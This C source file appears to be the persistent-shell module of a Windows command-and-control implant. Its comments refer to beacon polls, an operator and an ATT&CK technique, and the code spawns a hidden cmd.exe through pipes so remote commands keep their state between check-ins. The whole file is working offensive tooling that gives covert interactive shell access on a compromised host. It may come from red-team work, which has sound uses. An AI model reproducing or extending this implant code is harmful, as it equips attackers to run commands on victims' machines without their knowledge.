/*
 * shell.c — Persistent shell implementation (M1)
 *
 * Spawns cmd.exe /k with pipes. Each command is written to the
 * process's stdin and output is collected from stdout.
 *
 * The shell stays alive between beacon polls, giving the operator
 * a stateful session (cd, set, etc. persist).
 *
 * ATT&CK: T1059.003 (Windows Command Shell)
 */

#include "shell.h"
#include <stdio.h>
#include <string.h>

/* Timeout for reading command output (ms) */
#define SHELL_READ_TIMEOUT  10000

/* Sentinel to detect end of output (cmd prompt) */
#define SHELL_SENTINEL      "__S0P0WN3D_END__"

int shell_start(shell_session_t *sess)
{
    memset(sess, 0, sizeof(*sess));

    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    /* Create pipes */
    SECURITY_ATTRIBUTES sa = { sizeof(sa), NULL, TRUE };
    HANDLE stdin_read = NULL, stdin_write = NULL;
    HANDLE stdout_read = NULL, stdout_write = NULL;

    if (!CreatePipe(&stdin_read, &stdin_write, &sa, 0))
        return -1;
    if (!CreatePipe(&stdout_read, &stdout_write, &sa, 0)) {
        CloseHandle(stdin_read);
        CloseHandle(stdin_write);
        return -1;
    }

    /* Parent-side handles must not be inherited by child */
    SetHandleInformation(stdin_write, HANDLE_FLAG_INHERIT, 0);
    SetHandleInformation(stdout_read, HANDLE_FLAG_INHERIT, 0);

    si.hStdInput  = stdin_read;
    si.hStdOutput = stdout_write;
    si.hStdError  = stdout_write;
    si.dwFlags    = STARTF_USESTDHANDLES;

    /* Spawn cmd.exe /k (stays alive after each command) */
    wchar_t cmd_line[] = L"C:\\Windows\\System32\\cmd.exe /k echo ready";
    if (!CreateProcessW(
            NULL,
            cmd_line,
            NULL, NULL, TRUE,
            CREATE_NO_WINDOW, NULL, NULL, &si, &pi)) {
        CloseHandle(stdin_read);
        CloseHandle(stdin_write);
        CloseHandle(stdout_read);
        CloseHandle(stdout_write);
        return -1;
    }

    /* Close the child-side handles in the parent */
    CloseHandle(stdin_read);
    CloseHandle(stdout_write);

    /* Drain the initial "ready" output */
    Sleep(500);
    char drain[1024];
    DWORD avail = 0, bytes = 0;
    if (PeekNamedPipe(stdout_read, NULL, 0, NULL, &avail, NULL) && avail > 0) {
        if (avail > sizeof(drain) - 1) avail = sizeof(drain) - 1;
        ReadFile(stdout_read, drain, avail, &bytes, NULL);
    }

    sess->hProcess     = pi.hProcess;
    sess->hThread      = pi.hThread;
    sess->hStdinWrite  = stdin_write;
    sess->hStdoutRead  = stdout_read;
    sess->active       = 1;

    return 0;
}

int shell_exec(shell_session_t *sess, const char *cmd,
               char *output, size_t output_size)
{
    if (!sess->active) return -1;

    /* Check if process is still alive */
    DWORD exit_code;
    if (GetExitCodeProcess(sess->hProcess, &exit_code) &&
        exit_code != STILL_ACTIVE) {
        sess->active = 0;
        return -1;
    }

    /* Build the command with sentinel for output detection */
    char full_cmd[4096];
    snprintf(full_cmd, sizeof(full_cmd), "%s\r\necho %s\r\n", cmd, SHELL_SENTINEL);

    /* Write to stdin */
    DWORD written = 0;
    if (!WriteFile(sess->hStdinWrite, full_cmd, (DWORD)strlen(full_cmd),
                   &written, NULL)) {
        return -1;
    }

    /* Read output until sentinel or timeout */
    size_t total = 0;
    char chunk[512];
    DWORD bytes_read = 0;
    DWORD start_tick = GetTickCount();

    while (total < output_size - 1) {
        if (GetTickCount() - start_tick > SHELL_READ_TIMEOUT)
            break;

        DWORD avail = 0;
        if (!PeekNamedPipe(sess->hStdoutRead, NULL, 0, NULL, &avail, NULL))
            break;
        if (avail == 0) {
            Sleep(50);
            continue;
        }

        DWORD to_read = (avail < sizeof(chunk) - 1) ? avail : sizeof(chunk) - 1;
        if (!ReadFile(sess->hStdoutRead, chunk, to_read,
                      &bytes_read, NULL) || bytes_read == 0)
            break;

        if (total + bytes_read >= output_size - 1)
            bytes_read = (DWORD)(output_size - 1 - total);
        memcpy(output + total, chunk, bytes_read);
        total += bytes_read;

        output[total] = '\0';
        char *found = strstr(output, SHELL_SENTINEL);
        if (found) {
            *found = '\0';
            total = (size_t)(found - output);
            break;
        }
    }
    output[total] = '\0';

    return 0;
}

void shell_stop(shell_session_t *sess)
{
    if (!sess->active) return;

    /* Send exit command */
    const char *exit_cmd = "exit\r\n";
    DWORD written;
    WriteFile(sess->hStdinWrite, exit_cmd, (DWORD)strlen(exit_cmd), &written, NULL);

    /* Wait briefly for process to exit */
    WaitForSingleObject(sess->hProcess, 2000);

    /* Force kill if still running */
    if (GetExitCodeProcess(sess->hProcess, NULL) == 0) {
        DWORD code;
        GetExitCodeProcess(sess->hProcess, &code);
        if (code == STILL_ACTIVE)
            TerminateProcess(sess->hProcess, 0);
    }

    CloseHandle(sess->hProcess);
    CloseHandle(sess->hThread);
    CloseHandle(sess->hStdinWrite);
    CloseHandle(sess->hStdoutRead);
    sess->active = 0;
}